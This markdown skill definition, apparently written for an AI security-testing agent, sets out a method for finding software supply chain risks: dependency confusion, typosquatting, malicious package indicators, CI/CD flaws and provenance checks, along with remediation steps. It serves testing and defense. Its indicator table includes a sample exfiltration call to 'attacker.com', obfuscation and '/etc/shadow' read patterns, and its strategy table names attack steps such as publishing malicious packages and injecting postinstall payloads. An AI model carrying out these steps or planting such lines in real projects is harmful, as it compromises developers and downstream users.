---
id: "offensive-supply-chain"
name: "Supply Chain Attack Reconnaissance"
version: "1.0.0"
class_id: "supply_chain"
category: "offensive"
tier: "production"
status: "active"
author: "human"
created: "2026-12-03"
updated: "2026-12-04"
references: []
---

# Skill: Supply Chain Attack Reconnaissance

**Purpose:** Identify and analyze supply chain attack vectors in authorized environments. Focus on third-party dependencies, software components, and build chain vulnerabilities that could be exploited through trusted supply chains.

**Trigger conditions:** Authorized software projects, dependencies, or build environments within the engagement scope.

**Required inputs:** Dependency lists, build configuration, third-party component information, software bills of materials.

**Preconditions and authorization constraints:** Must have explicit authorization for the supply chain engagement scope. No supply chain testing outside authorized scope. Do not modify dependencies or build configurations beyond scope validation.

## Research Foundation

This skill integrates research from:
- **AgntX-Hunter** — Offensive/Redteam/Supply-Chain family skill (Supply Chain Attack Recon)
- **OWASP Top 10 2021/2025** — A06:2021 Vulnerable and Outdated Components → A03:2025 Software Supply Chain Failures
- **SLSA Framework** — Supply Chain Levels for Software Artifacts (Levels 1-4)
- **Research** — "Dependency Confusion" (Alex Birsan), "Typosquatting" (various), "Malicious Package Injection" (various), "Build System Compromise" (SolarWinds, CodeCov)
- **Tools** — Snyk, Dependabot, Renovate, OWASP Dependency Check, CycloneDX, Syft, Grype, Trivy, Cosign, Sigstore

---

## Methodology

### Phase 1: Discovery & Supply Chain Mapping
1. **Enumerate software components:**
   - **Direct dependencies:** `package.json`, `requirements.txt`, `pom.xml`, `build.gradle`, `go.mod`, `Cargo.toml`, `composer.json`
   - **Transitive dependencies:** Full dependency tree via lockfiles (`package-lock.json`, `yarn.lock`, `poetry.lock`, `Pipfile.lock`)
   - **Build dependencies:** CI/CD pipelines, build scripts, Dockerfiles, GitHub Actions, GitLab CI, Jenkins
   - **Runtime dependencies:** Container base images, OS packages, language runtimes
   - **Internal packages:** Private registries, monorepo shared packages

2. **Collect supply chain metadata:**
   - **SBOM (Software Bill of Materials):** CycloneDX, SPDX format via Syft, Trivy, cdxgen
   - **Provenance:** SLSA provenance, build attestations, Sigstore signatures
   - **Vulnerability data:** NVD, GHSA, OSV, Snyk advisories, vendor advisories
   - **License data:** SPDX license identifiers, compliance requirements

3. **Map trust relationships:**
   - **Registry trust:** npm, PyPI, Maven Central, Docker Hub, GitHub Packages, private registries
   - **Maintainer trust:** Known maintainers, compromised accounts, abandoned packages
   - **Build system trust:** CI/CD runners, build agents, artifact repositories
   - **Signing trust:** Key management, certificate authorities, transparency logs

### Phase 2: Vulnerability Analysis & Misconfiguration Detection

#### 1. Known Vulnerable Dependencies
| Category | Detection | Tools |
|---|---|---|
| **CVE matches** | Version in vulnerable range | OWASP Dependency Check, Grype, Trivy, Snyk |
| **GHSA/OSV matches** | GitHub Security Advisories | Dependabot, Renovate, `npm audit`, `pip-audit` |
| **Malicious packages** | Known malware in registry | Socket.dev, Phylum, OSS Index |
| **Unmaintained/abandoned** | No updates > 2 years, archived repo | `deps.dev`, `libraries.io`, GitHub archive status |
| **End-of-life runtimes** | Node.js < 18, Python < 3.8, Java < 11 | `endoflife.date`, runtime version checks |

#### 2. Dependency Confusion Attacks
| Vector | Description | Detection |
|---|---|---|
| **Internal package name squatting** | Public package with same name as private | Check public registries for internal package names |
| **Scope confusion** | `@company/pkg` vs `pkg` | Verify scoped vs unscoped packages |
| **Registry priority** | Public registry checked before private | `.npmrc`/`pip.conf` registry order |
| **Version confusion** | High version in public, low in private | Compare versions across registries |

#### 3. Typosquatting / Combosquatting
| Technique | Example | Detection |
|---|---|---|
| **Typosquatting** | `requsets` vs `requests`, `lodash` vs `lodash.js` | Levenshtein distance, common typos |
| **Combosquatting** | `requests-security`, `lodash-utils` | Prefix/suffix + legitimate name |
| **Homograph** | `reqµests` (Unicode), `requests` (Cyrillic) | Unicode normalization, IDN variants |
| **Scope jacking** | `@types/requests` (legit scope, fake pkg) | Verify scope ownership |

#### 4. Malicious Package Injection
| Type | Indicators | Detection |
|---|---|---|
| **Obfuscated code** | `eval(atob(...))`, minified without source map | Static analysis, `malicious-code` detectors |
| **Exfiltration** | `fetch('https://attacker.com/?data=' + env)` | Network call analysis, string search |
| **Cryptominer** | `crypto.createHash`, WebAssembly miners | CPU usage, known miner signatures |
| **Reverse shell** | `child_process.exec`, `net.connect` | Dangerous API usage |
| **Credential theft** | `process.env`, `fs.readFileSync('/etc/shadow')` | Sensitive file access, env access |
| **Dependency hijacking** | `postinstall` scripts, `preinstall` | `package.json` scripts analysis |

#### 5. Build System Compromise
| Vector | Description | Detection |
|---|---|---|
| **CI/CD config injection** | Malicious `.github/workflows/*.yml`, `.gitlab-ci.yml` | YAML parsing, secret injection patterns |
| **Build script compromise** | `build.sh`, `Makefile`, `package.json` scripts | Script analysis, unexpected commands |
| **Artifact poisoning** | Modified artifacts in registry | Signature verification, reproducibility |
| **Runner compromise** | Self-hosted runner access | Runner isolation, ephemeral runners |
| **Supply chain tool compromise** | Compromised `npm`, `pip`, `maven` binary | Binary verification, checksums |

#### 6. Provenance & Integrity Failures
| Failure | Description | Detection |
|---|---|---|
| **No SBOM** | Cannot verify components | SBOM generation required |
| **No signatures** | Unsigned artifacts | Cosign/Sigstore verification |
| **No provenance** | Unknown build origin | SLSA provenance attestation |
| **Unverified transitive deps** | Lockfile not committed/verified | Lockfile verification, `npm ci` |
| **Floating versions** | `^1.0.0`, `>=1.0.0`, `latest` | Pin exact versions |
| **Git tags mutable** | Tags can be moved | Signed tags, commit SHA pinning |

#### 7. CI/CD Pipeline Vulnerabilities
| Vulnerability | Description | Detection |
|---|---|---|
| **Secrets in logs** | `echo $SECRET`, `--password` in command | Log scanning, secret detection |
| **Untrusted code checkout** | `actions/checkout` without `persist-credentials: false` | Workflow analysis |
| **Privileged containers** | `privileged: true`, `docker.sock` mount | Security context analysis |
| **Injection in workflow** | `${{ github.event.issue.title }}` in `run:` | Expression injection patterns |
| **Artifact poisoning** | Unsigned artifacts promoted | Signature verification gates |

### Phase 3: Exploitation Strategy Selection

| Context | Primary Technique | Advanced |
|---|---|---|
| **Vulnerable dependency** | Exploit known CVE | Chain with other vulns |
| **Dependency confusion** | Publish malicious internal package | Target CI/CD consumers |
| **Typosquatting** | Publish typo package | Wait for mistyped install |
| **Malicious package** | Inject payload in `postinstall` | Target developer machines |
| **Build compromise** | Inject into CI/CD config | Persistent access |
| **Provenance bypass** | Forge signatures/attestations | Key compromise |

#### Technique-Specific Procedures:

**A. Dependency Confusion Testing**
1. **Extract internal package names:** Scan `package.json`, `requirements.txt`, monorepo configs
2. **Check public registries:** `npm view @company/internal-pkg`, `pip index versions internal-pkg`
3. **Test installation order:** `npm config get registry`, check `.npmrc` for registry priority
4. **Simulate attack:** Publish test package (with permission) → attempt install in target env

**B. Typosquatting Detection**
1. **Generate typo variants:** `requests` → `requsets`, `request`, `reqests`, `requestts`
2. **Check registry existence:** `npm view typo-package`, `pip index versions typo-package`
3. **Analyze download stats:** High downloads on typo package = active confusion
4. **Check maintainer:** Unknown/new maintainer on similar-name package

**C. Malicious Package Analysis**
1. **Static analysis:** `npm pack`, extract tarball, analyze `package.json` scripts
2. **Dynamic analysis:** Install in sandbox, monitor filesystem/network/process
3. **Check `postinstall`/`preinstall`/`prepare`:** Arbitrary code execution
4. **Analyze obfuscation:** `eval`, `Function`, `atob`, `btoa`, minified code without sourcemap

**D. Build Pipeline Analysis**
1. **Parse CI/CD configs:** `.github/workflows/*.yml`, `.gitlab-ci.yml`, `azure-pipelines.yml`, `Jenkinsfile`
2. **Check for injection:** `${{ github.event.* }}`, `${{ secrets.* }}` in `run:` commands
3. **Verify permissions:** `permissions:` block, least privilege
4. **Check artifact signing:** `cosign sign`, `slsa-verifier`, provenance generation

**E. SBOM & Provenance Verification**
1. **Generate SBOM:** `syft packages dir:. -o cyclonedx-json=sbom.json`
2. **Scan for vulns:** `grype sbom:sbom.json`, `trivy sbom sbom.json`
3. **Verify signatures:** `cosign verify-blob --signature sig --public-key key.pub artifact`
4. **Check SLSA provenance:** `slsa-verifier verify-artifact --provenance provenance.intoto.jsonl artifact`

### Phase 4: Risk Assessment & Prioritization

| Risk Factor | High | Medium | Low |
|---|---|---|---|
| **Vulnerability severity** | CVSS ≥ 9.0 | CVSS 4.0-8.9 | CVSS < 4.0 |
| **Exploit availability** | Public exploit/PoC | Theoretical | None |
| **Component reachability** | Directly called in code | Transitive, reachable | Unreachable |
| **Deployment exposure** | Internet-facing | Internal only | Build-time only |
| **Fix availability** | No patch, major breaking | Patch available, minor | Patch available, patch |
| **Supply chain position** | Direct dependency | Transitive (1 hop) | Deep transitive |

### Phase 5: Remediation & Hardening

| Control | Implementation |
|---|---|
| **Dependency pinning** | Exact versions in lockfiles, `npm ci`, `pip install -r requirements.txt` |
| **Private registry proxy** | Verdaccio, Nexus, Artifactory, GitHub Packages with upstream proxy |
| **Scoped packages** | `@company/*` for all internal packages |
| **Registry priority** | Private registry first in `.npmrc`/`pip.conf` |
| **SBOM generation** | Every build, stored in artifact registry |
| **Artifact signing** | Cosign/Sigstore, keyless signing with OIDC |
| **SLSA compliance** | Build Level 2+ (provenance, hermetic builds) |
| **Dependabot/Renovate** | Automated PRs for updates, grouped by severity |
| **Malware scanning** | Socket.dev, Phylum, OSS Index in CI |
| **Lockfile verification** | `npm ci`, `pip install --require-hashes` |
| **CI/CD hardening** | Least privilege, no secrets in logs, signed commits |

---

## Validation Criteria

| Test | Pass Criteria |
|---|---|
| Vulnerable dependency detection | Known CVE/GHSA matched in dependency tree |
| Dependency confusion | Internal package name found on public registry |
| Typosquatting | Typo variant exists with suspicious characteristics |
| Malicious package | Obfuscation, exfiltration, or dangerous APIs detected |
| Build pipeline issue | Injection, excessive permissions, unsigned artifacts |
| Provenance gap | Missing SBOM, signatures, or SLSA attestation |

---

## False Positive Reduction

| Scenario | Not a Vulnerability |
|---|---|
| Vulnerable but unreachable | Code path not executed |
| Dev-only dependency | Not in production build |
| Accepted risk | Documented, compensated by controls |
| False CVE match | Version constraint mismatch |
| Typo package legitimate | Known fork, different purpose |

---

## Attack Chains

| Chain | Initial | Intermediate | Final Impact |
|---|---|---|---|
| Dependency Confusion → RCE | Internal pkg name squatted | Malicious `postinstall` runs | Developer/CI machine compromise |
| Typosquatting → Credential Theft | Dev mistypes `npm install reqests` | Malicious package steals env | Cloud credentials, API keys stolen |
| Vulnerable Dependency → RCE | CVE in `lodash`/`requests` | Exploit via app code path | Application/server compromise |
| Build Compromise → Supply Chain | Malicious GitHub Action | Artifact poisoned in registry | Downstream consumers compromised |
| Malicious Maintainer → Backdoor | Legit maintainer compromised | Backdoor in patch release | All users of package compromised |
| Provenance Bypass → Unverified Code | Forged SLSA attestation | Untrusted code deployed | Production compromise |

---

## Evidence Requirements
- Dependency tree (lockfiles, SBOM)
- Vulnerability scan results (Grype, Trivy, Snyk, OWASP DepCheck)
- Registry search results (npm, PyPI, Maven, Docker)
- CI/CD configuration files
- Build logs, artifact signatures
- Provenance attestations (SLSA, in-toto)
- Reproduction steps

---

## Failure Modes
- All dependencies pinned to exact versions
- Private registry proxy with namespace isolation
- SBOM generated and verified for every build
- Artifacts signed with Cosign/Sigstore
- SLSA Level 3+ build provenance
- Dependabot/Renovate with auto-merge for patches
- Malware scanning in CI (Socket.dev, Phylum)
- Lockfile verification (`npm ci`, `pip install --require-hashes`)
- CI/CD least privilege, no secrets in logs
- Signed commits, protected branches
- Reproducible builds

---

## References and Provenance
- **Primary:** AgntX-Hunter Offensive/Redteam/Supply-Chain family skill (Supply Chain Attack Recon)
- **Primary:** OWASP Top 10 2025 — A03: Software Supply Chain Failures
- **Primary:** SLSA Framework — https://slsa.dev/
- **Research:** Alex Birsan — "Dependency Confusion" (2021)
- **Research:** "Typosquatting in Programming Language Package Managers" (2017)
- **Tool:** Syft — https://github.com/anchore/syft
- **Tool:** Grype — https://github.com/anchore/grype
- **Tool:** Cosign — https://github.com/sigstore/cosign
- **Tool:** SLSA Verifier — https://github.com/slsa-framework/slsa-verifier
- **Reference:** CWE-1099, CWE-502, CWE-829, CWE-830, CWE-1278

---

## Related Skills & Capabilities
- `skills/offensive/redteam/supply-chain/` — Supply chain family
- `skills/vuln-web/` — Vulnerable component mapping
- `capabilities/recon/sbom-generation/` — SBOM generation capability
- `capabilities/recon/dependency-analysis/` — Dependency analysis capability

---

## Tests and Acceptance Criteria
- System can describe supply chain attack reconnaissance purpose
- System can enumerate dependency confusion vectors
- System can identify typosquatting/combosquatting patterns
- System can analyze malicious package indicators
- System enforces safety constraints (scope, no package publishing)

## Purpose & Scope

Identify and analyze supply chain attack vectors in authorized environments. Focus on third-party dependencies, software components, and build chain vulnerabilities that could be exploited through trusted supply chains.

## Trigger Conditions

Authorized software projects, dependencies, or build environments within the engagement scope.

## Prerequisites & Inputs

Dependency lists, build configuration, third-party component information, software bills of materials.

## Authorization Requirements

Must have explicit authorization for the supply chain engagement scope. No supply chain testing outside authorized scope. Do not modify dependencies or build configurations beyond scope validation.

## Tool Requirements

Use the tools named in **Methodology**. Record the exact tool, version and invocation in the evidence bundle.

## Evidence Collection

- Dependency tree (lockfiles, SBOM)
- Vulnerability scan results (Grype, Trivy, Snyk, OWASP DepCheck)
- Registry search results (npm, PyPI, Maven, Docker)
- CI/CD configuration files
- Build logs, artifact signatures
- Provenance attestations (SLSA, in-toto)
- Reproduction steps

---

## Validation & False-Positive Rejection

| Test | Pass Criteria |
|---|---|
| Vulnerable dependency detection | Known CVE/GHSA matched in dependency tree |
| Dependency confusion | Internal package name found on public registry |
| Typosquatting | Typo variant exists with suspicious characteristics |
| Malicious package | Obfuscation, exfiltration, or dangerous APIs detected |
| Build pipeline issue | Injection, excessive permissions, unsigned artifacts |
| Provenance gap | Missing SBOM, signatures, or SLSA attestation |

---

| Scenario | Not a Vulnerability |
|---|---|
| Vulnerable but unreachable | Code path not executed |
| Dev-only dependency | Not in production build |
| Accepted risk | Documented, compensated by controls |
| False CVE match | Version constraint mismatch |
| Typo package legitimate | Known fork, different purpose |

---

## Output Format

Emit a structured finding: title, class_id, target, endpoint, severity, hypothesis, reproduction steps, evidence ids and impact.

## Failure & Stop Conditions

- All dependencies pinned to exact versions
- Private registry proxy with namespace isolation
- SBOM generated and verified for every build
- Artifacts signed with Cosign/Sigstore
- SLSA Level 3+ build provenance
- Dependabot/Renovate with auto-merge for patches
- Malware scanning in CI (Socket.dev, Phylum)
- Lockfile verification (`npm ci`, `pip install --require-hashes`)
- CI/CD least privilege, no secrets in logs
- Signed commits, protected branches
- Reproducible builds

---

## References & Provenance

- **Primary:** AgntX-Hunter Offensive/Redteam/Supply-Chain family skill (Supply Chain Attack Recon)
- **Primary:** OWASP Top 10 2025 — A03: Software Supply Chain Failures
- **Primary:** SLSA Framework — https://slsa.dev/
- **Research:** Alex Birsan — "Dependency Confusion" (2021)
- **Research:** "Typosquatting in Programming Language Package Managers" (2017)
- **Tool:** Syft — https://github.com/anchore/syft
- **Tool:** Grype — https://github.com/anchore/grype
- **Tool:** Cosign — https://github.com/sigstore/cosign
- **Tool:** SLSA Verifier — https://github.com/slsa-framework/slsa-verifier
- **Reference:** CWE-1099, CWE-502, CWE-829, CWE-830, CWE-1278

---

## Version History

- 1.0.0 (2026-12-04): normalised to the V3 skill contract; content unchanged.
